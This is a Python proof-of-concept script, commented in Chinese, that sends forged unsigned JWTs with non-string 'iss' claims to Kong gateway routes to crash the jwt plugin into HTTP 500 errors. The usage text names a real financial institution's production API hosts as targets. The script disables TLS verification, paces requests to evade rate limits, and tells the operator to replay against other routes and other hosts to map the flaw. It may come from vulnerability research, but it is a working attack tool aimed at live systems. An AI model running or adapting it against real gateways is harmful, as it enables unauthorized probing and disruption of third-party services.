#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Kong jwt 插件 iss claim 类型未校验 → 未捕获异常 500
用法: python3 kong_jwt_iss_type_confusion_500.py <GW_BASE> <PATH> [METHOD] [BODY]
  GW_BASE  例: https://api-gw.sicredi.com.br / https://api.sicredi.io
  PATH     例: /api/v0/external/<bff>/v1/xxx  ｜ /api/v1/sicredi/cards-api-gateway/order
              （须为挂 Kong jwt 插件的 route）
零依赖：urllib + 手工 base64url，签名段填 "aaaa"（插件在查表阶段即崩溃，签名不参与）。
"""
import base64, json, ssl, sys, time, urllib.request, urllib.error

def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def make(token_payload: dict) -> str:
    head = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64u(json.dumps(token_payload, separators=(",", ":")).encode())
    return f"{head}.{body}.aaaa"

# iss 的五种变异：只有字符串型应走 401 业务分支，其余应触发 500
CASES = [
    ("iss=null   (JSON null)",  {"iss": None,  "sub": "x"}),
    ("iss=[]     (array)",      {"iss": [],    "sub": "x"}),
    ("iss={}     (object)",     {"iss": {},    "sub": "x"}),
    ("iss=123    (number)",     {"iss": 123,   "sub": "x"}),
    ("iss=true   (boolean)",    {"iss": True,  "sub": "x"}),
    ('iss="null" (string)',     {"iss": "null","sub": "x"}),   # 对照：应 401/50B
    ("iss 缺失",                {"sub": "x"}),                 # 对照：应 401/42B
]

def req(url: str, token, method="GET", body=b""):
    r = urllib.request.Request(url, data=(body if method != "GET" else None), method=method)
    r.add_header("User-Agent", "Mozilla/5.0 (compatible; ARTEX-verify)")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    if method != "GET":
        r.add_header("Content-Type", "application/json")
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(r, timeout=20, context=ctx) as resp:
            return resp.status, resp.read()[:300]
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:300]

def main():
    base = sys.argv[1].rstrip("/")
    path = sys.argv[2] if len(sys.argv) > 2 else "/"
    method = (sys.argv[3].upper() if len(sys.argv) > 3 else "GET")
    body = (sys.argv[4].encode() if len(sys.argv) > 4 else b"{}")
    url = base + path

    print(f"[*] target route: {url}  ({method})")
    print("[*] 基线（无 Authorization）")
    s, b = req(url, None, method, body); print(f"    {s} {b[:120]!r}")
    time.sleep(3.2)

    for label, payload in CASES:
        tok = make(payload)
        s, b = req(url, tok, method, body)
        verdict = ""
        if s == 500 and b"An unexpected error" in b:
            verdict = "  <== 插件崩溃 (500)"
        print(f"[{s}] {label:24s} {b[:150]!r}{verdict}")
        time.sleep(3.2)   # 边缘限速：>=3s

    print("\n[判据] 非字符串 iss 全部 500 且字符串 iss / 缺省为 401 → Kong jwt 插件未校验 iss 类型")
    print("[下一步] 换同网关下另一条挂 jwt 的 route 重放确认影响面；换不挂 jwt 的 public route 应正常响应")
    print("[跨主机] 在另一台疑似同厂商 Kong 上重放，若三条 401 文案逐字一致 + 非字符串 iss 同 500/97B → 同一缺陷跨主机复现")

if __name__ == "__main__":
    main()